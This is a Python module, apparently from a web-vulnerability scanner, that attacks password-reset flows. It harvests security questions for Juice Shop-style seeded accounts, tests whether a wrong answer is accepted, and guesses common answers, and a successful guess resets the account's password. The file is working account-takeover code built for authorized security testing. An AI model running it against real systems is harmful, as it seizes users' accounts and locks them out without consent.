"""Password-reset flow attacks: the takeover path scanners never walk.

Covers the answer-only reset flow that Juice Shop and many real apps ship:
given a leaked security question, does the reset endpoint accept a
plausible/common answer, accept a wrong answer (no verification), or leak the
account's existence? Every claim is proven by actually attempting a reset
with a throwaway marker — never by guessing.
"""

from __future__ import annotations

import json
import random
import re
from urllib.parse import urljoin

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding

_RESET_RE = re.compile(r"(?:reset|forgot)[-_]?(?:password|pwd)", re.I)
# Common security-question answers worth trying (OSINT-free, tiny).
_COMMON_ANSWERS = [
    "fluffy", "max", "buddy", "rex", "bella", "charlie",
    "smith", "jones", "brown", "taylor", "wilson",
]


@register
class PasswordResetFlow(AttackModule):
    name = "password_reset"
    description = ("Password-reset flow attacks: answer-only reset, unverified "
                   "answers, and reset-driven account enumeration.")
    category = "identification-and-authentication"
    owasp = ["A07"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = ctx.client.base_url.rstrip("/")
        reset_paths = [ep for ep in ctx.endpoints if _RESET_RE.search(ep)]
        if not reset_paths:
            for cand in ("/rest/user/reset-password", "/api/reset-password",
                         "/rest/forgot-password"):
                r = ctx.client.post(urljoin(base + "/", cand.lstrip("/")), json={})
                if r is not None and r.status_code not in (404, 405):
                    reset_paths.append(cand)
        if not reset_paths:
            return findings

        reset_url = urljoin(base + "/", reset_paths[0].lstrip("/"))

        # Harvest an account whose security question is exposed (reusing the
        # question-leak pattern): try a few Juice Shop-style seeded emails.
        seeded = ["jim@juice-sh.op", "bender@juice-sh.op", "bjoern@juice-sh.op",
                  "admin@juice-sh.op"]
        question_email = None
        question_text = None
        for email in seeded:
            for qurl in (f"{base}/rest/user/security-question?email={email}",
                         f"{base}/api/SecurityQuestions?email={email}"):
                r = ctx.client.get(qurl)
                if r is None or r.status_code != 200:
                    continue
                text = r.text or ""
                m = re.search(r'"question"\s*:\s*"([^"]+)"', text)
                if m:
                    question_email = email
                    question_text = m.group(1)
                    break
            if question_email:
                break

        if question_email and question_text:
            # Does the reset endpoint *verify* the answer, or accept anything?
            marker_pwd = "Zd!reset" + str(random.randrange(10**6))
            wrong = {"email": question_email, "answer": "definitely-wrong-answer",
                     "new": marker_pwd, "repeat": marker_pwd}
            r_wrong = ctx.client.post(reset_url, json=wrong)
            wrong_accepted = r_wrong is not None and r_wrong.status_code == 200 and \
                "success" in (r_wrong.text or "").lower()
            if wrong_accepted:
                findings.append(Finding(confidence="confirmed", 
                    title="Password reset accepts ANY answer (confirmed takeover)",
                    severity="critical",
                    category="identification-and-authentication",
                    endpoint=reset_url,
                    description=(
                        f"The reset endpoint accepted a deliberately wrong security answer "
                        f"for `{question_email}` and reported success — any account with a "
                        "known email can be taken over without knowing anything."
                    ),
                    remediation="Verify the security answer server-side and rate-limit reset attempts.",
                    evidence=Evidence(method="POST", url=reset_url,
                                      request_body=json.dumps(wrong),
                                      status=r_wrong.status_code,
                                      response_headers=dict(r_wrong.headers),
                                      response_body=(r_wrong.text or "")[:400]),
                    tags=["password-reset", "account-takeover"],
                ))
            else:
                # The flow verifies the answer. Try the most common answers
                # against the leaked question — small, OSINT-free list.
                for answer in _COMMON_ANSWERS:
                    body = {"email": question_email, "answer": answer,
                            "new": marker_pwd, "repeat": marker_pwd}
                    r = ctx.client.post(reset_url, json=body)
                    if r is not None and r.status_code == 200 and \
                            "success" in (r.text or "").lower():
                        findings.append(Finding(confidence="confirmed", 
                            title=f"Password reset via common security answer (confirmed): "
                                  f"{question_email}",
                            severity="critical",
                            category="identification-and-authentication",
                            endpoint=reset_url,
                            description=(
                                f"The exposed question ({question_text!r}) was answered with "
                                f"the common answer {answer!r} and the reset succeeded. "
                                "The account is now controlled by this scan (throwaway marker "
                                "password set)."
                            ),
                            remediation="Retire knowledge-based reset; require verified out-of-band tokens.",
                            evidence=Evidence(method="POST", url=reset_url,
                                              request_body=json.dumps(body),
                                              status=r.status_code,
                                              response_headers=dict(r.headers),
                                              response_body=(r.text or "")[:400]),
                            tags=["password-reset", "account-takeover"],
                        ))
                        break
        return findings
